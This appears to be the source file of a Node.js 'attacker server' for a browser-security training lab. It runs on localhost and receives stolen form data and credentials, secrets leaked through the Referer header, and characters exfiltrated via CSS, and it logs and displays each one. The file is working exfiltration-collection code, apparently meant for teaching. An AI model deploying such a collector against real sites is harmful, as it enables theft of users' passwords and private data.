const express = require('express');
const app = express();

app.use(express.urlencoded({ extended: true }));
app.use(express.json());

// Log semua request
app.use((req, res, next) => {
  console.log('\n==========================================');
  console.log(`[${new Date().toLocaleTimeString()}] ${req.method} ${req.url}`);
  console.log('Headers:', JSON.stringify(req.headers, null, 2));
  if (Object.keys(req.query).length > 0) {
    console.log('Query:', req.query);
  }
  if (Object.keys(req.body).length > 0) {
    console.log('Body:', req.body);
  }
  console.log('==========================================\n');
  next();
});

// Lab 1: Form Injection endpoint
app.all('/steal', (req, res) => {
  console.log('🎯 LAB 1: FORM INJECTION SUCCESS!');
  console.log('Stolen data:', req.body || req.query);
  res.send(`
    <html>
    <head><style>body{background:#1a1a1a;color:#0f0;font-family:monospace;padding:50px;text-align:center}</style></head>
    <body>
      <h1>⚠️ ATTACKER SERVER ⚠️</h1>
      <h2>Lab 1: Form injection berhasil!</h2>
      <p>Data yang dicuri: ${JSON.stringify(req.body || req.query)}</p>
      <p>Check terminal attacker server untuk detail.</p>
    </body>
    </html>
  `);
});

// Lab 2: Password hijack endpoint
app.all('/steal-creds', (req, res) => {
  console.log('🎯 LAB 2: PASSWORD HIJACK SUCCESS!');
  console.log('Stolen credentials:', req.body || req.query);
  res.send(`
    <html>
    <head><style>body{background:#1a1a1a;color:#f00;font-family:monospace;padding:50px;text-align:center}</style></head>
    <body>
      <h1>⚠️ ATTACKER SERVER ⚠️</h1>
      <h2>Lab 2: Password manager hijack berhasil!</h2>
      <p>Username: ${req.body.username || req.query.username || 'N/A'}</p>
      <p>Password: ${req.body.password || req.query.password || 'N/A'}</p>
      <p>Check terminal attacker server untuk detail.</p>
    </body>
    </html>
  `);
});

// Lab 3: Referer leak endpoint
app.get('/leak', (req, res) => {
  const referer = req.headers.referer || req.headers.referrer || 'No referer';
  console.log('🎯 LAB 3: REFERER LEAK SUCCESS!');
  console.log('Full URL leaked:', referer);
  
  // Parse URL untuk extract secrets
  try {
    const url = new URL(referer);
    console.log('Secret parameters:', Object.fromEntries(url.searchParams));
  } catch (e) {}
  
  // Return 1x1 pixel
  res.setHeader('Content-Type', 'image/gif');
  res.send(Buffer.from('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7', 'base64'));
});

// Lab 4: CSS exfiltration endpoint
app.get('/exfil', (req, res) => {
  console.log('🎯 LAB 4: CSS EXFILTRATION!');
  console.log('Character leaked:', req.query.char);
  
  // Return 1x1 pixel
  res.setHeader('Content-Type', 'image/gif');
  res.send(Buffer.from('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7', 'base64'));
});

// Lab 5: Redirect endpoint
app.get('/redirect', (req, res) => {
  console.log('🎯 LAB 5: ANCHOR REDIRECT SUCCESS!');
  res.send(`
    <html>
    <head><style>body{background:#1a1a1a;color:#0ff;font-family:monospace;padding:50px;text-align:center}</style></head>
    <body>
      <h1>⚠️ ATTACKER SERVER ⚠️</h1>
      <h2>Lab 5: Anchor redirect berhasil!</h2>
      <p>User berhasil di-redirect ke attacker domain!</p>
      <p>Dari sini bisa: phishing, malware, social engineering, dll</p>
    </body>
    </html>
  `);
});

// Home page
app.get('/', (req, res) => {
  res.send(`
    <html>
    <head>
      <style>
        body{background:#1a1a1a;color:#0f0;font-family:monospace;padding:30px}
        h1{border-bottom:2px solid #0f0;padding-bottom:10px}
        .status{background:#2a2a2a;padding:20px;margin:20px 0;border-left:4px solid #0f0}
        code{background:#3a3a3a;padding:3px 8px;border-radius:3px}
      </style>
    </head>
    <body>
      <h1>⚠️ ATTACKER SERVER ACTIVE ⚠️</h1>
      <div class="status">
        <p>Server running on: <code>http://localhost:8080</code></p>
        <p>Status: <span style="color:#0f0">LISTENING FOR ATTACKS</span></p>
        <p>Check terminal untuk melihat data yang ter-leak!</p>
      </div>
      <h2>Endpoints:</h2>
      <ul>
        <li><code>POST /steal</code> - Lab 1 form injection</li>
        <li><code>POST /steal-creds</code> - Lab 2 password hijack</li>
        <li><code>GET /leak</code> - Lab 3 referer leak</li>
        <li><code>GET /exfil?char=X</code> - Lab 4 CSS exfiltration</li>
        <li><code>GET /redirect</code> - Lab 5 anchor redirect</li>
      </ul>
    </body>
    </html>
  `);
});

app.listen(8080, () => {
  console.log('\n⚠️  ATTACKER SERVER STARTED ⚠️');
  console.log('Listening on: http://localhost:8080');
  console.log('Ready to receive stolen data...\n');
});